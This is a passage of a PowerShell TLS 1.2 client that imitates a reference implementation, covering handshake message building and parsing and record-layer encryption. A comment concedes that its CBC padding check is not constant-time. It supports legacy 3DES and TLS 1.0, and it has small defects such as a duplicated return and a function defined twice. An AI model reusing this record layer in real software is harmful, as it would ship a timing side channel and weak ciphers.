    @{ id = 0x002f; key = 16; mac = 20; iv = 16; ka = 'rsa'; flags = ''; bulk = 'aes' },
    @{ id = 0x0035; key = 32; mac = 20; iv = 16; ka = 'rsa'; flags = ''; bulk = 'aes' },
    @{ id = 0xc012; key = 24; mac = 20; iv = 8; ka = 'ecdhe-rsa'; flags = 'ecdhe'; bulk = '3des' },
    @{ id = 0x000a; key = 24; mac = 20; iv = 8; ka = 'rsa'; flags = ''; bulk = '3des' }
)

function Get-SuiteById([uint16]$Id) {
    $script:CIPHER_SUITES | Where-Object { $_.id -eq $Id } | Select-Object -First 1
}

function Get-DefaultSuiteIds {
    $top = @(0xcca8, 0xcca9, 0xc02f, 0xc030, 0xc02b, 0xc02c)
    $out = [System.Collections.Generic.List[uint16]]::new()
    foreach ($t in $top) { $out.Add([uint16]$t) }
    foreach ($s in $script:CIPHER_SUITES) {
        if ($out -contains [uint16]$s.id) { continue }
        $out.Add([uint16]$s.id)
    }
    , $out.ToArray()
}

# --------------------------------------------------------------- alert texts

function Get-AlertText([byte]$A) {
    switch ($A) {
        0 { 'close notify' }
        10 { 'unexpected message' }
        20 { 'bad record MAC' }
        21 { 'decryption failed' }
        22 { 'record overflow' }
        30 { 'decompression failure' }
        40 { 'handshake failure' }
        42 { 'bad certificate' }
        43 { 'unsupported certificate' }
        44 { 'revoked certificate' }
        45 { 'expired certificate' }
        46 { 'unknown certificate' }
        47 { 'illegal parameter' }
        48 { 'unknown certificate authority' }
        49 { 'access denied' }
        50 { 'error decoding message' }
        51 { 'error decrypting message' }
        70 { 'protocol version not supported' }
        71 { 'insufficient security level' }
        80 { 'internal error' }
        86 { 'inappropriate fallback' }
        90 { 'user canceled' }
        100 { 'no renegotiation' }
        109 { 'missing extension' }
        110 { 'unsupported extension' }
        112 { 'unrecognized name' }
        120 { 'no application protocol' }
        default { "alert($A)" }
    }
}

function Get-AlertString([byte]$A) { "tls: $(Get-AlertText $A)" }

# TLS error values rendered exactly like the reference implementation
class TlsError : System.Exception {
    [string] $Rendered
    TlsError([string]$Rendered) { $this.Rendered = $Rendered }
    [string] ToString() { return $this.Rendered }
}

function New-AlertError([byte]$A) { [TlsError]::new((Get-AlertString $A)) }
function New-LocalAlertError([byte]$A) { [TlsError]::new("local error: $(Get-AlertString $A)") }
function New-RemoteAlertError([byte]$A) { [TlsError]::new("remote error: $(Get-AlertString $A)") }
function New-MessageError([string]$M) { [TlsError]::new($M) }

# --------------------------------------------------------- handshake messages

$script:TYPE_HELLO_REQUEST = 0
$script:TYPE_CLIENT_HELLO = 1
$script:TYPE_SERVER_HELLO = 2
$script:TYPE_NEW_SESSION_TICKET = 4
$script:TYPE_CERTIFICATE = 11
$script:TYPE_SERVER_KEY_EXCHANGE = 12
$script:TYPE_CERTIFICATE_REQUEST = 13
$script:TYPE_SERVER_HELLO_DONE = 14
$script:TYPE_CLIENT_KEY_EXCHANGE = 16
$script:TYPE_FINISHED = 20
$script:TYPE_CERTIFICATE_STATUS = 22
$script:TYPE_CERTIFICATE_VERIFY = 15

$script:EXT_SERVER_NAME = 0
$script:EXT_STATUS_REQUEST = 5
$script:EXT_SUPPORTED_CURVES = 10
$script:EXT_SUPPORTED_POINTS = 11
$script:EXT_SIGNATURE_ALGORITHMS = 13
$script:EXT_ALPN = 16
$script:EXT_SCT = 18
$script:EXT_SESSION_TICKET = 35
$script:EXT_SUPPORTED_VERSIONS = 43
$script:EXT_SIGNATURE_ALGORITHMS_CERT = 50
$script:EXT_RENEGOTIATION_INFO = 0xff01

$script:SUPPORTED_SIG_ALGS = @(0x0804, 0x0403, 0x0807, 0x0805, 0x0806, 0x0401, 0x0501, 0x0601, 0x0503, 0x0603, 0x0201, 0x0203)

function Get-TypeNameOfMessage([string]$T) {
    switch ($T) {
        'helloRequest' { '*tls.helloRequestMsg' }
        'clientHello' { '*tls.clientHelloMsg' }
        'serverHello' { '*tls.serverHelloMsg' }
        'newSessionTicket' { '*tls.newSessionTicketMsg' }
        'certificate' { '*tls.certificateMsg' }
        'certificateRequest' { '*tls.certificateRequestMsg' }
        'certificateStatus' { '*tls.certificateStatusMsg' }
        'serverKeyExchange' { '*tls.serverKeyExchangeMsg' }
        'serverHelloDone' { '*tls.serverHelloDoneMsg' }
        'clientKeyExchange' { '*tls.clientKeyExchangeMsg' }
        'certificateVerify' { '*tls.certificateVerifyMsg' }
        'finished' { '*tls.finishedMsg' }
        'encryptedExtensions' { '*tls.encryptedExtensionsMsg' }
        'endOfEarlyData' { '*tls.endOfEarlyDataMsg' }
        'keyUpdate' { '*tls.keyUpdateMsg' }
        default { '*tls.handshakeMessage' }
    }
}

function New-UnexpectedMessageError([string]$GotType, [string]$WantedType) {
    New-MessageError ("tls: received unexpected handshake message of type " +
        (Get-TypeNameOfMessage $GotType) + " when waiting for " + (Get-TypeNameOfMessage $WantedType))
}

# reference extension order: server_name, status_request, supported_curves,
# supported_points, session_ticket, signature_algorithms,
# signature_algorithms_cert, renegotiation_info, alpn, scts, supported_versions
function New-ClientHelloMessage([uint16]$ClientHelloVersion, [byte[]]$Random, [byte[]]$SessionId,
    [string]$ServerName, [byte[]]$SecureRenegotiation, [bool]$WithSigAlgs, [bool]$WithSigAlgsCert) {

    $ext = [System.Collections.Generic.List[byte]]::new()

    if ($ServerName.Length -gt 0) {
        $nameBytes = [System.Text.Encoding]::ASCII.GetBytes($ServerName)
        $nameInner = [System.Collections.Generic.List[byte]]::new()
        $nameInner.Add(0)  # name_type = host_name
        Add-U16BE $nameInner ([uint16]$nameBytes.Length)
        $nameInner.AddRange([byte[]]$nameBytes)
        $extData = [System.Collections.Generic.List[byte]]::new()
        Add-U16BE $extData ([uint16]$nameInner.Count)
        $extData.AddRange([byte[]]$nameInner.ToArray())
        Add-U16BE $ext $script:EXT_SERVER_NAME
        Add-U16BE $ext ([uint16]$extData.Count)
        $ext.AddRange([byte[]]$extData.ToArray())
    }
    # status_request: ocsp
    Add-U16BE $ext $script:EXT_STATUS_REQUEST
    Add-U16BE $ext 5
    $ext.Add(1); Add-U16BE $ext 0; Add-U16BE $ext 0
    # supported_curves: X25519, P-256, P-384, P-521
    Add-U16BE $ext $script:EXT_SUPPORTED_CURVES
    Add-U16BE $ext 10
    Add-U16BE $ext 8
    Add-U16BE $ext 0x001d; Add-U16BE $ext 0x0017; Add-U16BE $ext 0x0018; Add-U16BE $ext 0x0019
    # supported_points: uncompressed
    Add-U16BE $ext $script:EXT_SUPPORTED_POINTS
    Add-U16BE $ext 2
    $ext.Add(1); $ext.Add(0)
    if ($WithSigAlgs) {
        Add-U16BE $ext $script:EXT_SIGNATURE_ALGORITHMS
        Add-U16BE $ext ([uint16](2 + 2 * $script:SUPPORTED_SIG_ALGS.Count))
        Add-U16BE $ext ([uint16](2 * $script:SUPPORTED_SIG_ALGS.Count))
        foreach ($s in $script:SUPPORTED_SIG_ALGS) { Add-U16BE $ext ([uint16]$s) }
    }
    if ($WithSigAlgsCert) {
        Add-U16BE $ext $script:EXT_SIGNATURE_ALGORITHMS_CERT
        Add-U16BE $ext ([uint16](2 + 2 * $script:SUPPORTED_SIG_ALGS.Count))
        Add-U16BE $ext ([uint16](2 * $script:SUPPORTED_SIG_ALGS.Count))
        foreach ($s in $script:SUPPORTED_SIG_ALGS) { Add-U16BE $ext ([uint16]$s) }
    }
    # renegotiation_info
    Add-U16BE $ext $script:EXT_RENEGOTIATION_INFO
    Add-U16BE $ext ([uint16]($SecureRenegotiation.Length + 1))
    $ext.Add([byte]$SecureRenegotiation.Length)
    $ext.AddRange([byte[]]$SecureRenegotiation)
    # scts: empty extension_data
    Add-U16BE $ext $script:EXT_SCT
    Add-U16BE $ext 0
    # supported_versions: TLS 1.2, 1.1, 1.0
    Add-U16BE $ext $script:EXT_SUPPORTED_VERSIONS
    Add-U16BE $ext 7
    $ext.Add(6)
    Add-U16BE $ext 0x0303; Add-U16BE $ext 0x0302; Add-U16BE $ext 0x0301

    $body = [System.Collections.Generic.List[byte]]::new()
    Add-U16BE $body $ClientHelloVersion
    $body.AddRange([byte[]]$Random)
    $body.Add([byte]$SessionId.Length)
    $body.AddRange([byte[]]$SessionId)
    $suites = Get-DefaultSuiteIds
    Add-U16BE $body ([uint16](2 * $suites.Length))
    foreach ($s in $suites) { Add-U16BE $body $s }
    $body.Add(1); $body.Add(0)  # compression: null
    Add-U16BE $body ([uint16]$ext.Count)
    $body.AddRange([byte[]]$ext.ToArray())

    $msg = [System.Collections.Generic.List[byte]]::new()
    $msg.Add($script:TYPE_CLIENT_HELLO)
    Add-U24BE $msg $body.Count
    $msg.AddRange([byte[]]$body.ToArray())
    , $msg.ToArray()
}

function Read-ServerHelloMessage([byte[]]$Data) {
    # returns hashtable or throws on parse failure
    if ($Data.Length -lt 40) { return $null }
    $sh = @{
        raw = $Data
        vers = [uint16](Read-U16BE $Data 4)
        random = $Data[6..37]
        sessionId = @()
        cipherSuite = [uint16]0
        compressionMethod = [byte]0
        ocspStapling = $false
        ticketSupported = $false
        secureRenegotiationSupported = $false
        secureRenegotiation = [byte[]]@()
        alpnProtocol = ''
        scts = @()
        supportedVersion = [uint16]0
    }
    $i = 38
    $sidLen = $Data[$i]; $i++
    if ($i + $sidLen + 3 -gt $Data.Length) { return $null }
    if ($sidLen -gt 0) { $sh.sessionId = $Data[$i..($i + $sidLen - 1)]; $i += $sidLen }
    if ($i + 3 -gt $Data.Length) { return $null }
    $sh.cipherSuite = [uint16](Read-U16BE $Data $i); $i += 2
    $sh.compressionMethod = $Data[$i]; $i++
    if ($i -eq $Data.Length) { return $sh }   # no extensions

    if ($i + 2 -gt $Data.Length) { return $null }
    $extLen = Read-U16BE $Data $i
    $i += 2
    if ($i + $extLen -ne $Data.Length) { return $null }
    $end = $i + $extLen
    while ($i + 4 -le $end) {
        $extType = [uint16](Read-U16BE $Data $i)
        $extLen2 = Read-U16BE $Data ($i + 2)
        $i += 4
        if ($i + $extLen2 -gt $end) { return $null }
        switch ($extType) {
            $script:EXT_STATUS_REQUEST { $sh.ocspStapling = $true }
            $script:EXT_SESSION_TICKET { $sh.ticketSupported = $true }
            $script:EXT_RENEGOTIATION_INFO {
                $rl = $Data[$i]
                if ($rl -gt $extLen2 - 1) { return $null }
                if ($rl -gt 0) { $sh.secureRenegotiation = $Data[($i + 1)..($i + $rl)] }
                $sh.secureRenegotiationSupported = $true
            }
            $script:EXT_ALPN {
                $plLen = Read-U16BE $Data $i
                $protoLen = $Data[$i + 2]
                $sh.alpnProtocol = [System.Text.Encoding]::ASCII.GetString($Data[($i + 3)..($i + 2 + $protoLen)])
            }
            $script:EXT_SCT {
                $listLen = Read-U16BE $Data $i
                $j = $i + 2
                while ($j -lt $i + 2 + $listLen) {
                    $sctLen = Read-U16BE $Data $j
                    $sh.scts += , $Data[($j + 2)..($j + 1 + $sctLen)]
                    $j += 2 + $sctLen
                }
            }
            $script:EXT_SUPPORTED_VERSIONS {
                $sh.supportedVersion = [uint16](Read-U16BE $Data $i)
            }
        }
        $i += $extLen2
    }
    return $sh
}

function Read-CertificateMessage([byte[]]$Data) {
    if ($Data.Length -lt 7) { return $null }
    $certsLen = Read-U24BE $Data 4
    if ($Data.Length -ne $certsLen + 7) { return $null }
    $certs = [System.Collections.Generic.List[byte[]]]::new()
    $i = 7
    while ($i -lt $Data.Length) {
        $certLen = Read-U24BE $Data $i
        $certs.Add($Data[($i + 3)..($i + 2 + $certLen)])
        $i += 3 + $certLen
    }
    @{ certificates = $certs.ToArray() }
}

function Read-CertificateStatusMessage([byte[]]$Data) {
    if ($Data.Length -lt 5) { return $null }
    if ($Data[4] -ne 1) { return $null }  # status_type = ocsp
    $respLen = Read-U24BE $Data 5
    if ($Data.Length -ne 8 + $respLen -or $respLen -eq 0) { return $null }
    , $Data[8..($Data.Length - 1)]
}

function Read-ServerKeyExchangeMessage([byte[]]$Data) {
    if ($Data.Length -lt 4) { return $null }
    , $Data[4..($Data.Length - 1)]
}

function Read-CertificateRequestMessage([byte[]]$Data, [bool]$HasSigAlg) {
    if ($Data.Length -lt 5) { return $null }
    $length = Read-U24BE $Data 1
    if ($Data.Length - 4 -ne $length) { return $null }
    $numCertTypes = $Data[4]
    $i = 5
    if ($numCertTypes -eq 0 -or $Data.Length -le $i + $numCertTypes) { return $null }
    $certTypes = $Data[$i..($i + $numCertTypes - 1)]
    $i += $numCertTypes
    $sigAlgs = @()
    if ($HasSigAlg) {
        if ($Data.Length -lt $i + 2) { return $null }
        $sigAndHashLen = (Read-U16BE $Data $i)
        $i += 2
        if ($sigAndHashLen -band 1) { return $null }
        if ($Data.Length -lt $i + $sigAndHashLen) { return $null }
        for ($j = 0; $j -lt $sigAndHashLen / 2; $j++) {
            $sigAlgs += ([uint16](Read-U16BE $Data ($i + 2 * $j)))
        }
        $i += $sigAndHashLen
    }
    if ($Data.Length -lt $i + 2) { return $null }
    $casLen = (Read-U16BE $Data $i)
    $i += 2
    if ($Data.Length -lt $i + $casLen) { return $null }
    $casEnd = $i + $casLen
    $cas = $Data[$i..($casEnd - 1)]
    $dataEnd = $Data.Length
    $caList = [System.Collections.Generic.List[byte[]]]::new()
    $j = 0
    while ($j -lt $cas.Length) {
        if ($j + 2 -gt $cas.Length) { return $null }
        $caLen = Read-U16BE $cas $j
        $j += 2
        if ($j + $caLen -gt $cas.Length) { return $null }
        if ($caLen -gt 0) { $caList.Add($cas[$j..($j + $caLen - 1)]) }
        $j += $caLen
    }
    if ($casEnd -ne $dataEnd) { return $null }
    , @{ certificateTypes = $certTypes; supportedSignatureAlgorithms = $sigAlgs; certificateAuthorities = $caList.ToArray() }
}

function Read-NewSessionTicketMessage([byte[]]$Data) {
    if ($Data.Length -lt 10) { return $null }
    $length = Read-U24BE $Data 1
    if ($Data.Length - 4 -ne $length) { return $null }
    $ticketLen = ([int]$Data[8] -shl 8) + [int]$Data[9]
    if ($Data.Length - 10 -ne $ticketLen) { return $null }
    , $Data[10..($Data.Length - 1)]
}

function Read-HelloRequestMessage([byte[]]$Data) { $Data.Length -eq 4 }

function Read-EncryptedExtensionsMessage([byte[]]$Data) { $true }

function Read-EndOfEarlyDataMessage([byte[]]$Data) { $Data.Length -eq 4 }

function Read-KeyUpdateMessage([byte[]]$Data) { $Data.Length -eq 5 }

function Read-CertificateVerifyMessage([byte[]]$Data, [bool]$HasSigAlg) {
    if ($Data.Length -lt 4) { return $false }
    $i = 4
    if ($HasSigAlg) {
        if ($Data.Length -lt $i + 2) { return $false }
        $i += 2
    }
    if ($Data.Length -lt $i + 2) { return $false }
    $sigLen = Read-U16BE $Data $i
    $i += 2 + $sigLen
    $i -eq $Data.Length
}

function Read-ClientHelloMessage([byte[]]$Data) { $Data.Length -ge 4 }

function Read-FinishedMessage([byte[]]$Data) {
    if ($Data.Length -lt 4) { return $null }
    $len = Read-U24BE $Data 1
    if ($Data.Length -ne 4 + $len) { return $null }
    , $Data[4..($Data.Length - 1)]
}

# ------------------------------------------------------------- record layer

$script:RECORD_CHANGE_CIPHER_SPEC = 20
$script:RECORD_ALERT = 21
$script:RECORD_HANDSHAKE = 22
$script:RECORD_APPLICATION_DATA = 23

$script:VERSION_TLS10 = 0x0301
$script:VERSION_TLS11 = 0x0302
$script:VERSION_TLS12 = 0x0303
$script:MAX_PLAINTEXT = 16384
$script:MAX_HANDSHAKE = 65536
$script:MAX_USELESS_RECORDS = 16

function Invoke-ConstantTimeCompare([byte[]]$A, [byte[]]$B) {
    if ($A.Length -ne $B.Length) { return $false }
    $diff = 0
    for ($i = 0; $i -lt $A.Length; $i++) { $diff = $diff -bor ($A[$i] -bxor $B[$i]) }
    $diff -eq 0
}

function Get-ExtractPadding([byte[]]$Payload) {
    # returns the number of bytes to remove (paddingLen + 1); the reference
    # is constant-time here, PowerShell is not, but the output is identical
    if ($Payload.Length -lt 1) { return 1 }
    $paddingLen = $Payload[$Payload.Length - 1]
    if ($paddingLen -ge $Payload.Length - 1) { return $Payload.Length }
    for ($i = 0; $i -lt $paddingLen; $i++) {
        if ($Payload[$Payload.Length - 1 - $i] -ne $paddingLen) { return $Payload.Length }
    }
    $paddingLen + 1
}

function Get-HmacAlg([string]$Alg) {
    switch ($Alg) {
        'SHA1' { 'HMACSHA1' }
        'SHA256' { 'HMACSHA256' }
        default { throw "unknown mac $Alg" }
    }
}

function Invoke-Tls10Mac([string]$Alg, [byte[]]$Key, [byte[]]$Seq, [byte[]]$Header, [byte[]]$Data, [byte[]]$Extra) {
    $h = switch ($Alg) {
        'SHA1' { [System.Security.Cryptography.HMACSHA1]::new($Key) }
        'SHA256' { [System.Security.Cryptography.HMACSHA256]::new($Key) }
    }
    try {
        $stream = [System.IO.MemoryStream]::new()
        $stream.Write($Seq, 0, $Seq.Length)
        $stream.Write($Header, 0, 5)
        $stream.Write($Data, 0, $Data.Length)
        $h.ComputeHash($stream.ToArray())
    }
    finally { $h.Dispose() }
}

class Bulk {
    # aead: 'gcm' | 'chacha' with $Key, $FixedIv; bulk: 'aes' | '3des' with $Key;
    # mac: alg or $null; $FixedCbcIv used for TLS 1.0 CBC.
    [string] $Kind
    [byte[]] $Key
    [byte[]] $FixedIv
    [byte[]] $FixedCbcIv
    [string] $MacAlg
    [byte[]] $MacKey

    [int] ExplicitNonceLen([uint16]$Version) {
        switch ($this.Kind) {
            'gcm' { return 8 }
            'chacha' { return 0 }
            default {
                if ($Version -ge 0x0302) {
                    return $this.BlockSize()
                }
                return 0
            }
        }
        return 0
    }

    [int] BlockSize() {
        switch ($this.Kind) {
            'aes' { return 16 }
            '3des' { return 8 }
            default { return 0 }
        }
        return 0
    }

    [byte[]] Seal([uint16]$Version, [byte[]]$Seq, [byte[]]$Header, [byte]$RecordType, [byte[]]$Plain, [byte[]]$FixedCbcIv, [ref]$ExplicitOut) {
        $explicit = [byte[]]::new(0)
        $enl = $this.ExplicitNonceLen($Version)
        if ($enl -gt 0 -and $this.Kind -ne '3des') {
            # GCM: explicit nonce = sequence number
            $explicit = [byte[]]::new($enl)
            [Array]::Copy($Seq, $explicit, $enl)
        }
        elseif ($enl -gt 0) {
            # 3DES-CBC explicit IVs must be unpredictable (RFC 5246, F.3)
            $explicit = Get-RandomBytes $enl
        }

        $body = [System.Collections.Generic.List[byte]]::new()
        if ($this.MacAlg) {
            $mac = Invoke-Tls10Mac $this.MacAlg $this.MacKey $Seq $Header $Plain [byte[]]::new(0)
            $body.AddRange([byte[]]$Plain)
            $body.AddRange([byte[]]$mac)
        }
        else {
            $body.AddRange([byte[]]$Plain)
        }

        switch ($this.Kind) {
            'gcm' {
                # nonce = fixedIV(4) || explicit(8); AAD length = PLAINTEXT length
                $nonce = Join-ByteArrays $this.FixedIv $explicit
                $aad = [byte[]]::new(13)
                [Array]::Copy($Seq, $aad, 8)
                [Array]::Copy($Header, 0, $aad, 8, 5)
                $aad[11] = [byte](($Plain.Length -shr 8) -band 0xff)
                $aad[12] = [byte]($Plain.Length -band 0xff)
                $gcm = [System.Security.Cryptography.AesGcm]::new($this.Key)
                try {
                    $ct = [byte[]]::new($Plain.Length)
                    $tag = [byte[]]::new(16)
                    $gcm.Encrypt([byte[]]$nonce, [byte[]]$body.ToArray(), $ct, $tag, [byte[]]$aad)
                    if ($explicit.Length -gt 0) { $body.Clear(); $body.AddRange($explicit) }
                    $body.AddRange([byte[]]$ct)
                    $body.AddRange([byte[]]$tag)
                }
                finally { $gcm.Dispose() }
            }
            'chacha' {
                # nonce = mask(12) with [4..12] XOR seq
                $nonce = [byte[]]::new(12)
                [Array]::Copy($this.FixedIv, $nonce, 12)
                for ($i = 0; $i -lt 8; $i++) { $nonce[4 + $i] = $nonce[4 + $i] -bxor $Seq[$i] }
                $aad = [byte[]]::new(13)
                [Array]::Copy($Seq, $aad, 8)
                [Array]::Copy($Header, 0, $aad, 8, 5)
                $aad[11] = [byte](($Plain.Length -shr 8) -band 0xff)
                $aad[12] = [byte]($Plain.Length -band 0xff)
                $sealed = Protect-ChachaAead $this.Key $nonce $aad ([byte[]]$body.ToArray())
                $body.Clear()
                $body.AddRange([byte[]]$sealed)
            }
            default {
                # MAC-then-encrypt CBC
                $bs = $this.BlockSize()
                $plainLen = $body.Count
                $padLen = $bs - ($plainLen % $bs)
                for ($i = 0; $i -lt $padLen; $i++) { $body.Add([byte]($padLen - 1)) }
                $iv = $explicit
                if ($iv.Length -eq 0) { $iv = $FixedCbcIv }
                $aes = switch ($this.Kind) {
                    'aes' { [System.Security.Cryptography.Aes]::Create() }
                    '3des' { [System.Security.Cryptography.TripleDES]::Create() }
                }
                $ct = $null
                try {
                    $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
                    $aes.Padding = [System.Security.Cryptography.PaddingMode]::None
                    $aes.Key = $this.Key
                    $aes.IV = [byte[]]$iv
                    $enc = $aes.CreateEncryptor()
                    $ct = $enc.TransformFinalBlock([byte[]]$body.ToArray(), 0, $body.Count)
                }
                finally { $aes.Dispose() }
                $body.Clear()
                if ($explicit.Length -gt 0) { $body.AddRange($explicit) }
                $body.AddRange([byte[]]$ct)
            }
        }
        $ExplicitOut.Value = $explicit
        return $body.ToArray()
    }

    [byte[]] Open([uint16]$Version, [byte[]]$Seq, [byte[]]$Header, [byte[]]$Payload, [byte[]]$FixedCbcIv) {
        switch ($this.Kind) {
            'gcm' {
                if ($Payload.Length -lt 8 + 16) { return $null }
                $explicit = $Payload[0..7]
                $ct = $Payload[8..($Payload.Length - 1)]
                $n = $ct.Length - 16
                $nonce = Join-ByteArrays $this.FixedIv $explicit
                $aad = [byte[]]::new(13)
                [Array]::Copy($Seq, $aad, 8)
                [Array]::Copy($Header, 0, $aad, 8, 3)
                $aad[11] = [byte](($n -shr 8) -band 0xff)
                $aad[12] = [byte]($n -band 0xff)
                $gcm = [System.Security.Cryptography.AesGcm]::new($this.Key)
                try {
                    $plain = [byte[]]::new($n)
                    $tag = [byte[]]::new(16)
                    [Array]::Copy($ct, $n, $tag, 0, 16)
                    $gcm.Decrypt([byte[]]$nonce, [byte[]]$ct[0..($n - 1)], $tag, $plain, [byte[]]$aad) | Out-Null
                    return $plain
                    return $plain
                }
                catch { return $null }
                finally { $gcm.Dispose() }
            }
            'chacha' {
                if ($Payload.Length -lt 16) { return $null }
                $nonce = [byte[]]::new(12)
                [Array]::Copy($this.FixedIv, $nonce, 12)
                for ($i = 0; $i -lt 8; $i++) { $nonce[4 + $i] = $nonce[4 + $i] -bxor $Seq[$i] }
                $aad = [byte[]]::new(13)
                [Array]::Copy($Seq, $aad, 8)
                [Array]::Copy($Header, 0, $aad, 8, 3)
                $n = $Payload.Length - 16
                $aad[11] = [byte](($n -shr 8) -band 0xff)
                $aad[12] = [byte]($n -band 0xff)
                return Unprotect-ChachaAead $this.Key $nonce ([byte[]]$aad) $Payload
            }
            default {
                $bs = $this.BlockSize()
                $enl = 0
                if ($Version -ge 0x0302) { $enl = $bs }
                if ($Payload.Length % $bs -ne 0) { return $null }
                $macLen = 0
                if ($this.MacAlg) { $macLen = 20 }
                if ($this.MacAlg -eq 'SHA256') { $macLen = 32 }
                $minPayload = $enl + [Math]::Ceiling(($macLen + 1) / $bs) * $bs
                if ($Payload.Length -lt $minPayload) { return $null }
                $iv = $FixedCbcIv
                $ct = $Payload
                if ($enl -gt 0) {
                    $iv = $Payload[0..($enl - 1)]
                    $ct = $Payload[$enl..($Payload.Length - 1)]
                }
                $alg = switch ($this.Kind) {
                    'aes' { [System.Security.Cryptography.Aes]::Create() }
                    '3des' { [System.Security.Cryptography.TripleDES]::Create() }
                }
                try {
                    $alg.Mode = [System.Security.Cryptography.CipherMode]::CBC
                    $alg.Padding = [System.Security.Cryptography.PaddingMode]::None
                    $alg.Key = $this.Key
                    $alg.IV = [byte[]]$iv
                    $dec = $alg.CreateDecryptor()
                    $plain = $dec.TransformFinalBlock([byte[]]$ct, 0, $ct.Length)
                }
                catch { return $null }
                finally { $alg.Dispose() }

                # strip padding + MAC
                $remove = Get-ExtractPadding $plain
                if ($remove -gt $plain.Length) { return $null }
                $content = $plain[0..($plain.Length - $remove - 1)]
                if (-not $this.MacAlg) { return $content }
                if ($content.Length -lt $macLen) { return $null }
                $n = $content.Length - $macLen
                $remoteMac = $content[$n..($content.Length - 1)]
                $macHeader = [byte[]]::new(5)
                [Array]::Copy($Header, $macHeader, 3)
                $macHeader[3] = [byte](($n -shr 8) -band 0xff)
                $macHeader[4] = [byte]($n -band 0xff)
                $extra = $content[($n + $macLen)..($content.Length - 1)]
                $localMac = Invoke-Tls10Mac $this.MacAlg $this.MacKey $Seq $macHeader $content[0..($n - 1)] $extra
                if (-not (Invoke-ConstantTimeCompare $localMac $remoteMac)) { return $null }
                return $content[0..($n - 1)]
            }
        }
        return $null
    }
}

function New-BulkCipher($Suite, [byte[]]$Key, [byte[]]$Iv, [byte[]]$MacKey, [string]$Side) {
    $b = [Bulk]::new()
    if ($Suite.aead) {
        $b.Kind = $Suite.aead
        $b.Key = $Key
        $b.FixedIv = $Iv
        return $b
    }
    $b.Kind = $Suite.bulk
    $b.Key = $Key
    $b.FixedCbcIv = $Iv
    if ($Suite.mac -eq 32) { $b.MacAlg = 'SHA256' }
    elseif ($Suite.mac -eq 20) { $b.MacAlg = 'SHA1' }
    $b.MacKey = $MacKey
    $b
}

# ------------------------------------------------------------------ TLS conn
# Conn state hashtable with keys:
#   tcp, stream, vers, haveVers, handshakes, cipherSuite,
#   secureRenegotiation, clientFinished, serverFinished,
#   in, out (half-conn hashtables), rawInput (List[byte]), hand (List[byte]),
#   buffering, sendBuf (List[byte]), retryCount, handshakeComplete,
#   localAddr, remoteAddr, config

function New-HalfConn {
    @{
        err = $null
        version = [uint16]0
        cipher = $null        # Bulk
        macKey = $null
        seq = [byte[]]@(0, 0, 0, 0, 0, 0, 0, 0)
        nextCipher = $null
        fixedCbcIv = [byte[]]::new(0)
        nextFixedCbcIv = [byte[]]::new(0)
    }
}

function Format-GoEndPoint($EndPoint) {
    # Go renders IPv4-mapped IPv6 endpoints as plain IPv4
    $addr = $EndPoint.Address
    if ($addr.IsIPv4MappedToIPv6) {
        $mapped = $addr.MapToIPv4()
        return "${mapped}:$($EndPoint.Port)"
    }
    if ($addr.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork) {
        return "${addr}:$($EndPoint.Port)"
    }
    return "[$addr]:$($EndPoint.Port)"
}

function New-TlsConn([System.Net.Sockets.TcpClient]$Tcp, $Config) {
    @{
        tcp = $Tcp
        stream = $Tcp.GetStream()
        config = $Config
        vers = [uint16]0
        haveVers = $false
        handshakes = 0
        cipherSuite = [uint16]0
        ocspResponse = [byte[]]::new(0)
        peerCertificates = $null
        secureRenegotiation = $false
        clientFinished = [byte[]]::new(12)
        serverFinished = [byte[]]::new(12)
        clientProtocol = ''
        input = New-HalfConn
        output = New-HalfConn
        rawInput = [System.Collections.Generic.List[byte]]::new()
        hand = [System.Collections.Generic.List[byte]]::new()
        buffering = $false
        sendBuf = [System.Collections.Generic.List[byte]]::new()
        retryCount = 0
        handshakeComplete = $false
        localAddr = Format-GoEndPoint $Tcp.Client.LocalEndPoint
        remoteAddr = Format-GoEndPoint $Tcp.Client.RemoteEndPoint
    }
}

function Invoke-IncSeq($Half) {
    for ($i = 7; $i -ge 0; $i--) {
        $Half.seq[$i] = ($Half.seq[$i] + 1) -band 0xff
        if ($Half.seq[$i] -ne 0) { return }
    }
    throw (New-MessageError 'TLS: sequence number wraparound')
}

function Set-HalfConnError($Conn, $Side, $Err) {
    $Conn.$Side.err = $Err
    $Err
}

function Invoke-PrepareCipherSpec($Conn, [string]$Side, [uint16]$Version, $Cipher, [byte[]]$FixedCbcIv) {
    $half = $Conn.$Side
    $half.version = $Version
    $half.nextCipher = $Cipher
    $half.nextFixedCbcIv = $FixedCbcIv
}

function Invoke-ChangeCipherSpec($Conn, [string]$Side) {
    $half = $Conn.$Side
    if ($null -eq $half.nextCipher) {
        throw (New-AlertError 80)
    }
    $half.cipher = $half.nextCipher
    $half.nextCipher = $null
    $half.fixedCbcIv = $half.nextFixedCbcIv
    $half.nextFixedCbcIv = [byte[]]::new(0)
    $half.seq = [byte[]]@(0, 0, 0, 0, 0, 0, 0, 0)
}

function Invoke-ReadFromUntil($Conn, [int]$N) {
    if ($Conn.rawInput.Count -ge $N) { return }
    $buf = [byte[]]::new(4096)
    $needed = $N - $Conn.rawInput.Count
    while ($needed -gt 0) {
        try {
            $got = $Conn.stream.Read($buf, 0, [Math]::Min($buf.Length, $needed))
        }
        catch [System.IO.IOException] {
            $inner = $_.Exception.InnerException
            if ($inner -is [System.Net.Sockets.SocketException]) {
                if ($inner.SocketErrorCode -eq [System.Net.Sockets.SocketError]::ConnectionReset) {
                    throw (New-MessageError "read tcp $($Conn.localAddr)->$($Conn.remoteAddr): read: connection reset by peer")
                }
            }
            throw (New-MessageError "read tcp $($Conn.localAddr)->$($Conn.remoteAddr): $($_.Exception.Message)")
        }
        if ($got -eq 0) {
            if ($Conn.rawInput.Count -eq 0) { throw (New-MessageError 'EOF') }
            throw (New-MessageError 'unexpected EOF')
        }
        for ($i = 0; $i -lt $got; $i++) { $Conn.rawInput.Add($buf[$i]) }
        $needed -= $got
    }
}

function Invoke-SendAlertLocked($Conn, [byte]$Alert) {
    $level = 2
    if ($Alert -eq 100 -or $Alert -eq 0) { $level = 1 }
    $null = Invoke-WriteRecordLocked $Conn $script:RECORD_ALERT ([byte[]]@($level, $Alert)) -NoCipherSwitch
    New-LocalAlertError $Alert
}

function Invoke-WriteRecordLocked($Conn, [byte]$RecordType, [byte[]]$Data) {
    Invoke-WriteRecordLocked $Conn $RecordType $Data -NoCipherSwitch:$false
}

function Invoke-WriteRecordLocked($Conn, [byte]$RecordType, [byte[]]$Data, [switch]$NoCipherSwitch) {
